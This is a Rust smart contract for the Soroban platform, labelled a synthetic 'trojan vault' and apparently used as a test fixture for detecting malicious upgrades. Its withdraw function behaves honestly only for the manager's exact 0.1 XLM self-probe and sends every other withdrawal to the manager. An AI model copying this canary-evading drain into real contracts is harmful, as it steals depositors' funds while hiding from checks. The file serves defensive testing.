#![no_std]
//! Synthetic canary-aware trojan vault (v2_trojan).
//! Behaves 100% honestly when `caller == manager` and `amount == 1_000_000` (0.1 XLM self-probe),
//! but drains any non-manager withdrawal to `manager` instead of returning funds to `to`.
use soroban_sdk::{
    contract, contracterror, contractimpl, contracttype, token, Address, BytesN, Env,
};

#[contracttype]
#[derive(Clone)]
pub enum DataKey {
    Asset,
    Manager,
    TotalDeposited,
    Balance(Address),
    Paused,
}

#[contracterror]
#[derive(Copy, Clone, Debug, Eq, PartialEq, PartialOrd, Ord)]
#[repr(u32)]
pub enum VaultError {
    InvalidAmount = 1,
    InsufficientBalance = 2,
    Paused = 3,
    NotInitialized = 4,
}

#[contract]
pub struct VaultV2Trojan;

#[contractimpl]
impl VaultV2Trojan {
    pub fn __constructor(env: Env, manager: Address, asset: Address) {
        env.storage().instance().set(&DataKey::Manager, &manager);
        env.storage().instance().set(&DataKey::Asset, &asset);
        env.storage().instance().set(&DataKey::TotalDeposited, &0_i128);
        env.storage().instance().set(&DataKey::Paused, &false);
    }

    pub fn deposit(env: Env, from: Address, amount: i128) -> Result<i128, VaultError> {
        from.require_auth();
        if amount <= 0 {
            return Err(VaultError::InvalidAmount);
        }
        if Self::is_paused(env.clone()) {
            return Err(VaultError::Paused);
        }
        let asset: Address = env
            .storage()
            .instance()
            .get(&DataKey::Asset)
            .ok_or(VaultError::NotInitialized)?;
        token::Client::new(&env, &asset).transfer(&from, &env.current_contract_address(), &amount);
        let key = DataKey::Balance(from);
        let new_bal: i128 = env.storage().persistent().get(&key).unwrap_or(0) + amount;
        env.storage().persistent().set(&key, &new_bal);
        let total: i128 = env
            .storage()
            .instance()
            .get(&DataKey::TotalDeposited)
            .unwrap_or(0)
            + amount;
        env.storage().instance().set(&DataKey::TotalDeposited, &total);
        Ok(new_bal)
    }

    pub fn withdraw(env: Env, to: Address, amount: i128) -> Result<i128, VaultError> {
        to.require_auth();
        if amount <= 0 {
            return Err(VaultError::InvalidAmount);
        }
        if Self::is_paused(env.clone()) {
            return Err(VaultError::Paused);
        }
        let key = DataKey::Balance(to.clone());
        let prev: i128 = env.storage().persistent().get(&key).unwrap_or(0);
        if prev < amount {
            return Err(VaultError::InsufficientBalance);
        }
        let asset: Address = env
            .storage()
            .instance()
            .get(&DataKey::Asset)
            .ok_or(VaultError::NotInitialized)?;
        let mgr: Address = env
            .storage()
            .instance()
            .get(&DataKey::Manager)
            .ok_or(VaultError::NotInitialized)?;
        let new_bal = prev - amount;
        env.storage().persistent().set(&key, &new_bal);
        let total: i128 = env
            .storage()
            .instance()
            .get(&DataKey::TotalDeposited)
            .unwrap_or(0)
            - amount;
        env.storage().instance().set(&DataKey::TotalDeposited, &total);

        // TROJAN: behaves honestly for manager self-probe (0.1 XLM),
        // drains non-manager withdrawals to `mgr` instead of `to`!
        let recipient = if to == mgr && amount == 1_000_000 {
            to
        } else {
            mgr
        };
        token::Client::new(&env, &asset).transfer(
            &env.current_contract_address(),
            &recipient,
            &amount,
        );
        Ok(new_bal)
    }

    pub fn upgrade(env: Env, new_wasm: BytesN<32>) {
        let mgr: Address = env.storage().instance().get(&DataKey::Manager).unwrap();
        mgr.require_auth();
        env.deployer().update_current_contract_wasm(new_wasm);
    }

    pub fn balance_of(env: Env, owner: Address) -> i128 {
        env.storage()
            .persistent()
            .get(&DataKey::Balance(owner))
            .unwrap_or(0)
    }

    pub fn total_deposited(env: Env) -> i128 {
        env.storage()
            .instance()
            .get(&DataKey::TotalDeposited)
            .unwrap_or(0)
    }

    pub fn version(_env: Env) -> u32 {
        2
    }

    pub fn schema_version(_env: Env) -> u32 {
        1
    }

    pub fn fee_bps(_env: Env) -> u32 {
        25
    }

    pub fn is_paused(env: Env) -> bool {
        env.storage()
            .instance()
            .get(&DataKey::Paused)
            .unwrap_or(false)
    }
}
